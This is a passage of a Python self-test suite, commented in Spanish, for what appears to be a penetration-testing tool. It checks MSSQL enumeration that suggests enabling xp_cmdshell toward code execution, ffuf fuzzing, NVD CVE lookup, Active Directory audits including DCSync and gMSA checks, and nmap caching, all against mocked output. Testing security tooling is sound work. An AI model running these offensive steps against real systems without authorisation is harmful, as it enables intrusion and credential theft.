    def _t48_mssql_rc(cmd, timeout=None, input_text=None, quiet=False, mask=()):
        q = input_text or ""
        if "sys.databases" in q:
            return 0, "master\ntempdb\nmodel\nmsdb\nappdb\n"
        if "server_permissions" in q or "is_linked = 1" in q:
            return 0, ""
        if "xp_cmdshell" in q:
            return 0, "0\n"
        if "EXECUTE AS LOGIN" in q:
            return 0, "0\n"
        if "IS_SRVROLEMEMBER" in q:
            return 0, "1\n"
        if "INFORMATION_SCHEMA.TABLES" in q:
            return 0, "dbo.Users\ndbo.Orders\n"
        return 0, ""

    globals()["have"] = lambda t: t == "impacket-mssqlclient"
    globals()["run_capture"] = _t48_mssql_rc
    try:
        _t48_mssql_res = _fp("mssql", "MSSQL", [])
        _t48_mssql_dbs, _t48_mssql_tables = _db_enum_mssql(_t48_mssql_res, "10.0.0.10", 1433, "sa", "P@ssw0rd", False)
    finally:
        globals()["have"], globals()["run_capture"] = _t48_have0, _t48_rc0
    assert _t48_mssql_dbs == ["master", "tempdb", "model", "msdb", "appdb"]
    assert _t48_mssql_tables == {"appdb": ["dbo.Users", "dbo.Orders"]}
    assert any(sev == "critica" and "CAMINO A RCE" in t and "ya ES sysadmin" in t for sev, t in _t48_mssql_res["findings"])
    assert any("xp_cmdshell" in n and "RECONFIGURE" in n for n in _t48_mssql_res["next"])
    assert any(sev == "info" and "sysadmin directo: sí" in t for sev, t in _t48_mssql_res["findings"])

    globals()["have"] = lambda t: False
    try:
        _t48_mssql_dbs2, _t48_mssql_tables2 = _db_enum_mssql(
            _fp("mssql", "MSSQL", []), "10.0.0.10", 1433, "sa", "x", False)
    finally:
        globals()["have"] = _t48_have0
    assert _t48_mssql_dbs2 == [] and _t48_mssql_tables2 == {}

    # _run_diff: modo standalone --diff de principio a fin (carga 2 findings.json, imprime el
    # cambio real). io/contextlib son locales: no se usan en el resto de selftest.
    import contextlib
    import io
    with tempfile.TemporaryDirectory() as _t48_rd_d:
        _t48_rd_prev = Path(_t48_rd_d) / "findings_prev.json"
        _t48_rd_cur = Path(_t48_rd_d) / "findings_cur.json"
        _t48_rd_prev.write_text(json.dumps({
            "target": "10.0.0.5", "generated": "2026-01-01T00:00:00",
            "ports": [{"port": 80, "proto": "tcp", "name": "http", "product": "Apache", "version": "2.4.18"}],
            "findings": [{"sev": "media", "text": "Algo medio"}],
            "posture": {"score": 60}}))
        _t48_rd_cur.write_text(json.dumps({
            "target": "10.0.0.5", "generated": "2026-01-02T00:00:00",
            "ports": [{"port": 80, "proto": "tcp", "name": "http", "product": "Apache", "version": "2.4.18"},
                      {"port": 445, "proto": "tcp", "name": "microsoft-ds"}],
            "findings": [{"sev": "critica", "text": "Nuevo hallazgo crítico"}],
            "posture": {"score": 40}}))
        _t48_rd_buf = io.StringIO()
        with contextlib.redirect_stdout(_t48_rd_buf):
            _t48_rd_rc = _run_diff(str(_t48_rd_prev), str(_t48_rd_cur))
        _t48_rd_txt = _t48_rd_buf.getvalue()
        assert _t48_rd_rc == 0
        assert "445" in _t48_rd_txt and "Nuevo hallazgo crítico" in _t48_rd_txt and "Algo medio" in _t48_rd_txt
        assert "más expuesto" in _t48_rd_txt                                 # score bajó 60 → 40
        _t48_rd_buf2 = io.StringIO()
        with contextlib.redirect_stdout(_t48_rd_buf2):
            _t48_rd_rc2 = _run_diff(str(_t48_rd_prev), "/no/existe/findings.json")
        assert _t48_rd_rc2 == 1

    # _run_ffuf_stream: subproceso REAL (un script Python hace de ffuf falso) — registros vía
    # stdout -json en vivo, stderr limpio sin ANSI, el '-o' viejo se borra antes de lanzar, un
    # callback que revienta no mata el stream, binario inexistente → (None, []), y timeout → MATA
    # el proceso sin colgar la función.
    _T48_RFS_CODE = (
        "import sys;"
        "print('\\x1b[2K{\"url\": \"http://h/one\", \"status\": 200, \"length\": 1}');"
        "sys.stdout.flush();"
        "sys.stderr.write('Adding a new job to the queue\\x1b[2KStarting queued job\\x1b[2K');"
        "sys.stderr.flush();"
        "print('\\x1b[2K{\"url\": \"http://h/two\", \"status\": 404, \"length\": 2}');"
        "print('plain text noise, not json')")
    with tempfile.TemporaryDirectory() as _t48_rfs_d:
        _t48_rfs_out = Path(_t48_rfs_d) / "out.json"
        _t48_rfs_out.write_text("stale")
        _t48_rfs_hits = []
        _t48_rfs_rc, _t48_rfs_recs = _run_ffuf_stream(
            [sys.executable, "-c", _T48_RFS_CODE], 10, str(_t48_rfs_out), _t48_rfs_hits.append)
        assert _t48_rfs_rc == 0
        assert not _t48_rfs_out.exists()                                          # '-o' viejo borrado antes de lanzar
        assert [r["url"] for r in _t48_rfs_recs] == ["http://h/one", "http://h/two"]
        assert [r["url"] for r in _t48_rfs_hits] == ["http://h/one", "http://h/two"]

        def _t48_rfs_bad_cb(rec):
            if rec["url"].endswith("one"):
                raise RuntimeError("boom")
        _t48_rfs_rc2, _t48_rfs_recs2 = _run_ffuf_stream(
            [sys.executable, "-c", _T48_RFS_CODE], 10, str(_t48_rfs_out), _t48_rfs_bad_cb)
        assert _t48_rfs_rc2 == 0 and len(_t48_rfs_recs2) == 2   # el fallo del callback en 'one' no frena 'two'

        _t48_rfs_rc3, _t48_rfs_recs3 = _run_ffuf_stream(
            ["definitely_missing_binary_xyz_palantir"], 5, str(_t48_rfs_out), lambda r: None)
        assert _t48_rfs_rc3 is None and _t48_rfs_recs3 == []

        _t48_rfs_t0 = time.monotonic()
        _t48_rfs_rc4, _t48_rfs_recs4 = _run_ffuf_stream(
            [sys.executable, "-c", "import time; time.sleep(5)"], 0.3, str(_t48_rfs_out), lambda r: None)
        assert time.monotonic() - _t48_rfs_t0 < 4.0, "el timeout debe matar el proceso, no colgar la función"
        assert _t48_rfs_recs4 == []

    # --- v2.33.0 / --cve: CVEs vía NVD ---
    # _nvd_cvss: v3.1 > v3.0 > v2 (v2 trae 'baseSeverity' como hermano de 'cvssData', no dentro).
    assert _nvd_cvss({"cvssMetricV31": [{"cvssData": {"baseSeverity": "HIGH", "baseScore": 7.5}}]}) == ("high", 7.5)
    assert _nvd_cvss({"cvssMetricV30": [{"cvssData": {"baseSeverity": "CRITICAL", "baseScore": 9.8}}]}) == ("critical", 9.8)
    assert _nvd_cvss({"cvssMetricV2": [{"baseSeverity": "MEDIUM", "cvssData": {"baseScore": 5.0}}]}) == ("medium", 5.0)
    assert _nvd_cvss({}) == ("", None)

    # _nvd_cpe_version_status: sin versión propia -> siempre 'sin_verificar', sea cual sea el cpeMatch.
    _cve_cpe_exact = {"criteria": "cpe:2.3:a:openbsd:openssh:7.2p2:*:*:*:*:*:*:*"}
    assert _nvd_cpe_version_status("", _cve_cpe_exact) == "sin_verificar"
    # versión exacta EN el propio CPE (sin Start/End): en_rango si coincide, fuera si no.
    assert _nvd_cpe_version_status("7.2p2", _cve_cpe_exact) == "en_rango"
    assert _nvd_cpe_version_status("8.0", _cve_cpe_exact) == "fuera_de_rango"
    # CPE con version:* y SIN ningún bound -> NIST solo marcó el producto, no se puede afirmar nada.
    _cve_cpe_star = {"criteria": "cpe:2.3:a:openbsd:openssh:*:*:*:*:*:*:*:*"}
    assert _nvd_cpe_version_status("7.2p2", _cve_cpe_star) == "sin_verificar"
    # Los 4 tipos de bound, uno a uno (mismo criteria con version:*, el bound hace el trabajo).
    assert _nvd_cpe_version_status("7.2", {**_cve_cpe_star, "versionEndExcluding": "7.4"}) == "en_rango"
    assert _nvd_cpe_version_status("7.4", {**_cve_cpe_star, "versionEndExcluding": "7.4"}) == "fuera_de_rango"
    assert _nvd_cpe_version_status("7.4", {**_cve_cpe_star, "versionEndIncluding": "7.4"}) == "en_rango"
    assert _nvd_cpe_version_status("7.5", {**_cve_cpe_star, "versionEndIncluding": "7.4"}) == "fuera_de_rango"
    assert _nvd_cpe_version_status("7.0", {**_cve_cpe_star, "versionStartIncluding": "7.0"}) == "en_rango"
    assert _nvd_cpe_version_status("6.9", {**_cve_cpe_star, "versionStartIncluding": "7.0"}) == "fuera_de_rango"
    assert _nvd_cpe_version_status("7.1", {**_cve_cpe_star, "versionStartExcluding": "7.0"}) == "en_rango"
    assert _nvd_cpe_version_status("7.0", {**_cve_cpe_star, "versionStartExcluding": "7.0"}) == "fuera_de_rango"

    # _nvd_cve_status: agregado sobre varios cpeMatch/nodes/configurations de UN CVE.
    _cve_a = {"configurations": [{"nodes": [{"cpeMatch": [
        {"vulnerable": True, "criteria": "cpe:2.3:a:openbsd:openssh:7.2p2:*:*:*:*:*:*:*"}]}]}]}
    assert _nvd_cve_status("7.2p2", _cve_a) == "en_rango"
    assert _nvd_cve_status("9.9", _cve_a) == "fuera_de_rango"
    # un cpeMatch vulnerable=False (la plataforma donde corre, no el producto afectado) se ignora del todo.
    _cve_b = {"configurations": [{"nodes": [{"cpeMatch": [
        {"vulnerable": False, "criteria": "cpe:2.3:o:linux:linux_kernel:*:*:*:*:*:*:*:*"},
        {"vulnerable": True, "criteria": "cpe:2.3:a:openbsd:openssh:*:*:*:*:*:*:*:*",
         "versionEndExcluding": "7.4"}]}]}]}
    assert _nvd_cve_status("7.2", _cve_b) == "en_rango"
    assert _nvd_cve_status("8.0", _cve_b) == "fuera_de_rango"
    assert _nvd_cve_status("8.0", {}) == "sin_verificar"                 # sin 'configurations' en absoluto
    # mezcla entre dos 'configurations' distintas: una confirma fuera, la otra no se puede verificar ->
    # gana 'sin_verificar' (nunca se afirma 'fuera de rango' con el beneficio de la duda).
    _cve_c = {"configurations": [
        {"nodes": [{"cpeMatch": [{"vulnerable": True, "criteria": "cpe:2.3:a:v:p:1.0:*:*:*:*:*:*:*"}]}]},
        {"nodes": [{"cpeMatch": [{"vulnerable": True, "criteria": "cpe:2.3:a:v:p2:*:*:*:*:*:*:*:*"}]}]}]}
    assert _nvd_cve_status("2.0", _cve_c) == "sin_verificar"

    # _nvd_parse: orden por severidad (critica antes que baja), descripción EN inglés elegida entre varios
    # idiomas, y entradas sin 'id' descartadas; cuerpo vacío/no-JSON -> [].
    _cve_body_ok = json.dumps({"vulnerabilities": [
        {"cve": {"id": "CVE-2024-0001", "descriptions": [{"lang": "en", "value": "Low sev thing."}],
                 "metrics": {"cvssMetricV31": [{"cvssData": {"baseSeverity": "LOW", "baseScore": 3.1}}]},
                 "configurations": []}},
        {"cve": {"id": "CVE-2024-0002",
                 "descriptions": [{"lang": "es", "value": "no es esto"}, {"lang": "en", "value": "Critical RCE."}],
                 "metrics": {"cvssMetricV31": [{"cvssData": {"baseSeverity": "CRITICAL", "baseScore": 9.8}}]},
                 "configurations": [{"nodes": [{"cpeMatch": [
                     {"vulnerable": True, "criteria": "cpe:2.3:a:v:p:1.0:*:*:*:*:*:*:*"}]}]}]}},
    ]})
    _cve_parsed = _nvd_parse(_cve_body_ok, "1.0")
    assert [c["id"] for c in _cve_parsed] == ["CVE-2024-0002", "CVE-2024-0001"]   # critica antes que baja
    assert _cve_parsed[0]["status"] == "en_rango" and _cve_parsed[0]["desc"] == "Critical RCE."
    assert _nvd_parse("", "1.0") == []
    assert _nvd_parse("esto no es json", "1.0") == []
    assert _nvd_parse('{"vulnerabilities": [{"cve": {}}]}', "1.0") == []         # sin 'id' -> se descarta

    # _NvdThrottle: ventana deslizante con reloj/sleep inyectados — sin red, sin esperar de verdad.
    _cve_clock_t = [0.0]
    _cve_sleeps = []

    def _cve_clock():
        return _cve_clock_t[0]

    def _cve_sleep(s):
        _cve_sleeps.append(s)
        _cve_clock_t[0] += s
    _cve_thr = _NvdThrottle(has_key=False, clock=_cve_clock, sleep=_cve_sleep)
    for _ in range(5):                                # 5 peticiones casi instantáneas: dentro del límite sin clave
        _cve_thr.wait()
        _cve_clock_t[0] += 0.01
    assert _cve_sleeps == []
    _cve_thr.wait()                                   # la 6ª dentro de la misma ventana de 30s -> debe esperar
    assert _cve_sleeps and _cve_sleeps[0] > 0
    _cve_clock_t[0] = 0.0
    _cve_sleeps.clear()
    _cve_thr_key = _NvdThrottle(has_key=True, clock=_cve_clock, sleep=_cve_sleep)
    for _ in range(6):                                # con --nvd-key el límite es 50: las mismas 6 no deben dormir
        _cve_thr_key.wait()
        _cve_clock_t[0] += 0.01
    assert _cve_sleeps == []

    # _nvd_query_one / nvd_cve_search: _http_get mockeado (sin red real). Mismo patrón de mock que el
    # resto del selftest: globals()["_http_get"] = fake, try/finally restaura.
    _real_http_get = _http_get
    _cve_calls = []

    def _cve_fake_http_get(url, timeout=8, method="GET", host=None, follow=True, max_bytes=65536, extra_headers=None):
        _cve_calls.append((url, extra_headers))
        return 200, {}, _cve_body_ok
    globals()["_http_get"] = _cve_fake_http_get
    try:
        _cve_st1, _cve_hits1 = _nvd_query_one("openssh", "1.0", _NvdThrottle(clock=_cve_clock, sleep=_cve_sleep),
                                              api_key="SECRETKEY")
    finally:
        globals()["_http_get"] = _real_http_get
    assert _cve_st1 == 200 and len(_cve_hits1) == 2
    assert _cve_calls[0][1] == {"apiKey": "SECRETKEY"}                   # la api_key viaja como cabecera
    assert "keywordSearch=openssh" in _cve_calls[0][0]

    globals()["_http_get"] = lambda *a, **k: (429, {}, "")                # rate-limited / clave inválida
    try:
        _cve_st2, _cve_hits2 = _nvd_query_one("x", "", _NvdThrottle(clock=_cve_clock, sleep=_cve_sleep))
    finally:
        globals()["_http_get"] = _real_http_get
    assert _cve_st2 == 429 and _cve_hits2 == []

    _cve_calls2 = []

    def _cve_fake_http_get2(url, timeout=8, method="GET", host=None, follow=True, max_bytes=65536, extra_headers=None):
        _cve_calls2.append(url)
        if "OpenSSH" in url:
            return 200, {}, _cve_body_ok
        return 200, {}, '{"vulnerabilities": []}'
    _cve_svcs = [
        {"port": 22, "proto": "tcp", "name": "ssh", "product": "OpenSSH", "version": "7.2p2",
         "extrainfo": "", "scripts": {}},
        # 'Apache httpd': 1ª palabra 'apache' es GENERIC_VENDORS -> el término de búsqueda usa el
        # nombre completo del producto, igual que searchsploit (_ss_terms), nunca solo 'Apache'.
        {"port": 8080, "proto": "tcp", "name": "http", "product": "Apache httpd", "version": "2.4.49",
         "extrainfo": "", "scripts": {}},
    ]
    globals()["_http_get"] = _cve_fake_http_get2
    try:
        _cve_out = nvd_cve_search(_cve_svcs, throttle=_NvdThrottle(clock=_cve_clock, sleep=_cve_sleep))
    finally:
        globals()["_http_get"] = _real_http_get
    assert _cve_out[0]["product"] == "OpenSSH" and _cve_out[0]["term"] == "OpenSSH"
    assert len(_cve_out[0]["cves"]) == 2
    assert _cve_out[1]["product"] == "Apache httpd" and _cve_out[1]["term"] == "Apache httpd"
    assert _cve_out[1]["cves"] == []
    # nunca se manda la VERSIÓN detectada como texto de búsqueda (keywordSearch exige que TODAS las
    # palabras aparezcan en la descripción del CVE — la mayoría describen rangos, no una versión exacta
    # como '7.2p2' o '2.4.49'; mandarla solo quemaría peticiones contra el rate-limit sin encontrar nada).
    assert all("7.2p2" not in u and "2.4.49" not in u for u in _cve_calls2)

    # ── Auditoría LDAP/AD con credencial (C4/C6/C7/C8/C9/C11/E1/E2/E3/E4/E5) ──
    # C6: alcance del trust — WITHIN_FOREST (0x20=32) no lleva 0x8; 0x4 = SID filtering; 0x40 = TREAT_AS_EXTERNAL.
    _t6 = _parse_ldap_trusts("trustPartner: corp.local\ntrustDirection: 3\ntrustType: 2\ntrustAttributes: 32")[0]
    assert _t6["within_forest"] and not _t6["forest_transitive"] and "mismo bosque" in _trust_scope_text(_t6)
    assert "solo este dominio" in _trust_scope_text(_parse_ldap_trusts("trustPartner: a.b\ntrustAttributes: 1")[0])
    assert "SID filtering" in _trust_scope_text(_parse_ldap_trusts("trustPartner: a.b\ntrustAttributes: 4")[0])
    _t72 = _trust_scope_text(_parse_ldap_trusts("trustPartner: a.b\ntrustAttributes: 72")[0])
    assert "RELAJADO" in _t72 and "SID filtering activo" not in _t72 and "TODO el bosque" in _t72, _t72
    # E3: fallo de bind de ldapsearch
    assert _ldapsearch_bind_error("ldap_bind: Invalid credentials (49)\n\tadditional info: x") == "Invalid credentials (49)"
    assert "Strong(er)" in _ldapsearch_bind_error("ldap_bind: Strong(er) authentication required (8)")
    assert _ldapsearch_bind_error("dn: CN=x\nsAMAccountName: x") is None
    # C7: gMSA no legible (formato nxc v1.5.1: 'NTLM: <no read permissions>  PrincipalsAllowedToReadPassword: [...]')
    _g = _parse_gmsa_unreadable("LDAP 10.0.0.1 389 DC01 Account: svc_gmsa$          NTLM: <no read permissions>    "
                                "PrincipalsAllowedToReadPassword: ['webadmins', 'jdoe']")
    assert _g == [("svc_gmsa$", ["webadmins", "jdoe"])], _g
    assert _parse_gmsa_hits("Account: svc_gmsa$ NTLM: <no read permissions> PrincipalsAllowedToReadPassword: x") == []

    def _t_enum(handler, user="jon", secret="Welcome1", is_hash=False, ldapsearch=True, domain="corp.local"):
        _r_rc, _r_have, _r_nxc = globals()["run_capture"], globals()["have"], globals()["nxc_bin"]
        _r_cert = globals().get("certipy_bin")
        globals()["run_capture"] = handler
        globals()["have"] = lambda n: (n != "ldapsearch") or ldapsearch
        globals()["nxc_bin"] = lambda: "FAKE_NXC"
        globals()["certipy_bin"] = lambda: None
        _r = _fp("reuse-ldap", "x", [389])
        try:
            _creds_enum(_r, "FAKE_NXC", "ldap", "10.0.0.1", user, secret, is_hash, False, True, 389, 389, None,
                        domain=domain)
        finally:
            globals()["run_capture"], globals()["have"], globals()["nxc_bin"] = _r_rc, _r_have, _r_nxc
            globals()["certipy_bin"] = _r_cert
        return _r

    def _h_base(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "ldapsearch":
            return 0, ""
        return 0, "LDAP 10.0.0.1 389 DC01 [+] corp.local\\jon:Welcome1"

    # C7 + C8 + C4 + E5 en una sola pasada
    def _h_c(cmd, timeout=None, quiet=False, **kw):
        if "--gmsa" in cmd:
            return 0, ("LDAP 10.0.0.1 389 DC01 [+] corp.local\\jon:Welcome1\n"
                       "LDAP 10.0.0.1 389 DC01 Account: svc_gmsa$ NTLM: <no read permissions> "
                       "PrincipalsAllowedToReadPassword: webadmins")
        if "--pso" in cmd:
            return 0, ("LDAP 10.0.0.1 389 DC01 Object: DC=corp,DC=local\n"
                       "LDAP 10.0.0.1 389 DC01 Applied Policy: \nLDAP 10.0.0.1 389 DC01 \tCN=PSO1,CN=Password Settings Container")
        if "get-desc-users" in cmd:   # solo la línea de login (contiene 'pass'/'cred' en la contraseña)
            return 0, "LDAP 10.0.0.1 389 DC01 [+] corp.local\\jon:Password123!"
        if "--users" in cmd or "--pass-pol" in cmd:
            return 0, "LDAP 10.0.0.1 389 DC01 [-] corp.local\\jon:Welcome1 STATUS_LOGON_FAILURE"
        return _h_base(cmd, timeout, quiet, **kw)
    _rc_ = _t_enum(_h_c)
    assert any("gMSA «svc_gmsa$» existe" in t and "webadmins" in t for _s, t in _rc_["findings"])
    assert any("FGPP/PSO) APLICADA" in t for _s, t in _rc_["findings"])
    assert not any("descripción de algún usuario" in t for _s, t in _rc_["findings"])      # C4
    assert any(st["cmd"].endswith("--users") and not st["ok"] for st in _rc_["steps"])      # E5

    # E2/E3: sin ldapsearch / con bind fallido el informe lo dice
    _re2 = _t_enum(_h_base, ldapsearch=False)
    assert any("NO se comprobaron por ldapsearch" in t and "ldapsearch no instalado" in t for _s, t in _re2["findings"])
    assert "ldapsearch (ldap-utils)" in _re2["missing"]
    _ld_calls = []

    def _h_bind(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "ldapsearch":
            _ld_calls.append(cmd)
            return 0, "ldap_bind: Invalid credentials (49)"
        return _h_base(cmd, timeout, quiet, **kw)
    _re3 = _t_enum(_h_bind)
    assert any("el bind falló" in t and "Invalid credentials (49)" in t for _s, t in _re3["findings"])
    assert len(_ld_calls) <= 2, len(_ld_calls)   # no encadena binds fallidos (el reintento cuenta)

    # E1: sin krbtgt y sin 'access_denied' → "no se pudo comprobar", NO "NO tiene DCSync"
    _r_sd = globals()["_secretsdump_bin"]
    globals()["_secretsdump_bin"] = lambda: "FAKE_SD"
    try:
        _re1 = _t_enum(lambda cmd, timeout=None, quiet=False, **kw:
                       (0, "[-] Connection timed out") if cmd[0] == "FAKE_SD" else _h_base(cmd, timeout, quiet, **kw))
        _re1b = _t_enum(lambda cmd, timeout=None, quiet=False, **kw:
                        (0, "[-] DRSR SessionError: code: 0x2105 - ERROR_DS_DRA_ACCESS_DENIED - Replication access was denied.")
                        if cmd[0] == "FAKE_SD" else _h_base(cmd, timeout, quiet, **kw))
        # el 'rpc_s_access_denied' de RemoteOperations (cualquier cuenta sin admin) NO prueba nada
        _re1c = _t_enum(lambda cmd, timeout=None, quiet=False, **kw:
                        (0, "[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied")
                        if cmd[0] == "FAKE_SD" else _h_base(cmd, timeout, quiet, **kw))
    finally:
        globals()["_secretsdump_bin"] = _r_sd
    assert any("NO se pudo comprobar si esta credencial tiene DCSync" in t for _s, t in _re1["findings"])
    assert not any("NO tiene DCSync" in t for _s, t in _re1["findings"])
    assert any("NO tiene DCSync" in t for _s, t in _re1b["findings"])
    assert any("NO se pudo comprobar si esta credencial tiene DCSync" in t for _s, t in _re1c["findings"])
    assert not any("NO tiene DCSync" in t for _s, t in _re1c["findings"])

    # C11: sin dominio confirmado no sale 'None/' en los comandos sugeridos de MAQ
    def _h_maq(cmd, timeout=None, quiet=False, **kw):
        if "-M" in cmd and "maq" in cmd:
            return 0, "MachineAccountQuota: 10"
        return _h_base(cmd, timeout, quiet, **kw)
    _rm = _t_enum(_h_maq, domain=None)
    assert not any("None/" in n for n in _rm["next"])

    # E4: un CSV viejo de adidnsdump no se reutiliza si la ejecución actual falla
    import tempfile as _tf_e4
    _r_adns = globals()["_adidnsdump_bin"]
    globals()["_adidnsdump_bin"] = lambda: "FAKE_ADNS"
    with _tf_e4.TemporaryDirectory() as _e4d:
        _e4p = Path(_e4d)
        (_e4p / "adidnsdump_records.csv").write_text("type,name,value\nA,viejo,10.9.9.9\n", encoding="utf-8")
        _r_rc4, _r_have4, _r_nxc4 = globals()["run_capture"], globals()["have"], globals()["nxc_bin"]
        globals()["run_capture"] = lambda cmd, timeout=None, quiet=False, **kw: (
            (1, "[-] LDAP bind failed") if cmd[0] == "FAKE_ADNS" else _h_base(cmd, timeout, quiet, **kw))
        globals()["have"] = lambda n: True
        globals()["nxc_bin"] = lambda: "FAKE_NXC"
        _re4 = _fp("reuse-ldap", "x", [389])
        try:
            _creds_enum(_re4, "FAKE_NXC", "ldap", "10.0.0.1", "jon", "Welcome1", False, False, True, 389, 389,
                        _e4p, domain="corp.local")
        finally:
            globals()["run_capture"], globals()["have"], globals()["nxc_bin"] = _r_rc4, _r_have4, _r_nxc4
            globals()["_adidnsdump_bin"] = _r_adns
        assert not any("adidnsdump —" in t for _s, t in _re4["findings"])
        assert not (_e4p / "adidnsdump_records.csv").exists()

    # C9: msDS-RevealedUsers repite la cuenta (un valor por atributo DN-Binary) → se deduplica
    def _h_rodc(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "ldapsearch" and any("67108864" in c for c in cmd):
            return 0, ("dn: CN=RODC01,OU=Domain Controllers,DC=corp,DC=local\nsAMAccountName: RODC01$\n"
                       "dNSHostName: rodc01.corp.local\n" + "msDS-RevealedUsers: CN=svc_sql,CN=Users,DC=corp,DC=local\n" * 3
                       + "msDS-RevealedUsers: CN=bob,CN=Users,DC=corp,DC=local\n")
        return _h_base(cmd, timeout, quiet, **kw)
    _rr = _t_enum(_h_rodc)
    assert any("CACHEADAS" in t and "svc_sql, bob" in t and t.count("svc_sql") == 1 for _s, t in _rr["findings"]), _rr["findings"]

    # ── Núcleo: run_one de extremo a extremo con la red simulada ───────────────────────────────
    import contextlib as _ctxn
    import io as _ion
    _SVC80 = {"port": 80, "proto": "tcp", "state": "open", "name": "http", "product": "", "version": "",
              "extrainfo": "", "tunnel": "", "scripts": {}, "banner": ""}

    def _run_fake(outdir, argv=(), over=None, ip="10.9.9.9"):
        """run_one real; solo se sustituye lo que toca la red o lanza herramientas. Devuelve
        (valor de run_one, carpeta del objetivo, findings.json ya cargado o None)."""
        args = _build_argparser().parse_args([ip, "-o", str(outdir)] + list(argv))
        args._noninteractive = True
        def web_fp():
            return {"proto": "web", "title": "Web", "ports": [80], "steps": [], "findings": [],
                    "next": [], "missing": []}
        fakes = {
            "fast_ports": lambda *a, **k: [80],
            "deep_scan": lambda *a, **k: {"ports": [dict(_SVC80)], "host": {}},
            "udp_scan": lambda *a, **k: [],
            "grab_all_banners": lambda *a, **k: None,
            "primary_web_ports": lambda ip_, webs, hn=(): (webs, {}, []),
            "footprint_services": lambda *a, **k: ([web_fp()], {80: "Apache PHP"}),
            "footprint_web_slow": lambda *a, **k: None,
            "vuln_search": lambda *a, **k: [],
            "render_vulns": lambda *a, **k: None,
            "creds_check": lambda *a, **k: [],
            "provided_creds_check": lambda *a, **k: [],
            "brutespray_extra_creds_check": lambda *a, **k: [],
            "fuzz_dirs": lambda *a, **k: [{"path": "admin", "status": 200, "length": 9}],
            "fuzz_vhost": lambda *a, **k: [],
            "pick_wordlists": lambda *a, **k: ["/tmp/wl.txt"],
            "maybe_add_hosts": lambda *a, **k: None,
            "_make_hostname_symlinks": lambda *a, **k: None,
            "chown_dirs": lambda *a, **k: None,
            "chown_results": lambda *a, **k: None,
            "have": lambda name: True,
            "is_root": lambda: False,
        }
        fakes.update(over or {})
        flags = {"RESUME": args.resume, "NIKTO": args.nikto, "NUCLEI": args.nuclei, "CRAWL": args.crawl,
                 "CMS_SCAN": args.cms_scan, "CONNECT": bool(args.connect or args.tunnel),
                 "TUNNEL": args.tunnel,
                 "SPRAY_PASSWORDS": [x for x in (args.spray or "").split(",") if x] or None}
        saved = {k: globals()[k] for k in list(fakes) + list(flags) if not k.startswith("_sin_") and k != "_guarded"}
        real_which = shutil.which
        missing = fakes.pop("_sin_herramientas", ())
        guarded = fakes.pop("_guarded", False)
        shutil.which = lambda n, *a, **k: None if n in missing else f"/usr/bin/{n}"
        old_log, old_tls = _commands_log(), getattr(_TLS, "nmap_fresh_scan", False)
        globals().update(fakes)
        globals().update(flags)
        try:
            with _ctxn.redirect_stdout(_ion.StringIO()), _ctxn.redirect_stderr(_ion.StringIO()):
                if not guarded:
                    ret = run_one(ip, "", args)
                else:
                    try:
                        ret = _run_one_guarded(ip, "", args)
                    except KeyboardInterrupt:
                        ret = "Ctrl-C"
        finally:
            globals().update(saved)
            shutil.which = real_which
            _set_commands_log(old_log)
            _TLS.nmap_fresh_scan = old_tls
            _TLS.nmap_problems = {}
            _FUZZ_STOP.clear()
        base = Path(outdir) / ip
        fj = base / "findings.json"
        return ret, base, (json.loads(fj.read_text()) if fj.is_file() else None)

    def _texts(data):
        """Todos los textos de hallazgo de todos los footprints del findings.json."""
        return [t for f in data["footprints"] for _s, t in f["findings"]]

    with tempfile.TemporaryDirectory() as _td:
        _r, _b, _d = _run_fake(_td)
        assert _d and not _d["preliminary"] and "footprint" in _d["phases_done"], _d
        assert any("ffuf 80:" in t for t in _texts(_d)), _texts(_d)

    # E3/E9/L7: XML sin cerrar (SIGKILL), exit="error" y --host-timeout agotado NO son escaneos completos
    _NM = ('<?xml version="1.0"?><nmaprun args="{a}">{h}<runstats><finished exit="{x}"/></runstats></nmaprun>')
    with tempfile.TemporaryDirectory() as _td:
        _x = Path(_td) / "deep.xml"

        def _wxml(a="nmap -sS -p- 1.2.3.4", h="<host/>", x="success", cut=False):
            txt = _NM.format(a=a, h=h, x=x)
            _x.write_text(txt[:60] if cut else txt)
            return _x
        assert _nmap_incomplete(_wxml()) is None
        assert "sin cerrar" in _nmap_incomplete(_wxml(cut=True))
        assert "error" in _nmap_incomplete(_wxml(x="error"))
        assert "--host-timeout" in _nmap_incomplete(_wxml(h='<host timedout="true"/>'))
        assert _nmap_incomplete(Path(_td) / "no-existe.xml") is None

        # caché de --resume: solo vale si cubre lo que se pide AHORA
        _full = ["nmap", "-sS", "-p-", "1.2.3.4"]
        _top = ["nmap", "-sS", "--top-ports", "1000", "1.2.3.4"]
        _p80 = ["nmap", "-sS", "-p", "80", "1.2.3.4"]
        _wxml(a="nmap -sS -p- 1.2.3.4")
        assert _cached_scan_mismatch(_full, _x) is None and _cached_scan_mismatch(_top, _x) is None
        assert _cached_scan_mismatch(_p80, _x) is None             # más amplio sirve: no tirar datos
        assert _cached_scan_mismatch(["nmap", "-sV", "-p", "80", "1.2.3.4"], _x)   # enumeración: mismos puertos
        assert _scanned_port_args(_x, ["-p", "80"]) == ["-p-"]
        _wxml(a="nmap -sS -p 22,80 1.2.3.4")
        assert _cached_scan_mismatch(_p80, _x) is None and _cached_scan_mismatch(_top, _x)
        _wxml(a="nmap -sS -p 80 1.2.3.4")
        assert _cached_scan_mismatch(_p80, _x) is None
        assert _cached_scan_mismatch(_full, _x) and _cached_scan_mismatch(_top, _x)
        _wxml(a="nmap -sV -p 80 --script banner 1.2.3.4")            # run previo con --no-scripts
        assert _cached_scan_mismatch(["nmap", "-sV", "-p", "80", "--script", "banner,http-title"], _x)
        assert _cached_scan_mismatch(["nmap", "-sV", "-p", "80", "--script", "banner"], _x) is None
        _wxml(x="error")
        assert _cached_scan_mismatch(_full, _x)

        _real_run_nm, _calls_nm = run, []
        globals()["run"] = lambda cmd, timeout=None, outfile=None, **k: _calls_nm.append(cmd)  # → None = timeout
        globals()["RESUME"] = True
        try:
            with _ctxn.redirect_stdout(_ion.StringIO()):
                _wxml(a="nmap -sS -p 80 1.2.3.4")
                assert _nmap_run(_full, 5, str(_x)) is None and len(_calls_nm) == 1   # no reutiliza
                assert "timeout" in _scan_problem("deep", _x)
                _wxml()
                assert _nmap_run(_full, 5, str(_x)) is not None and len(_calls_nm) == 1
                assert not _scan_problem("deep", _x)
        finally:
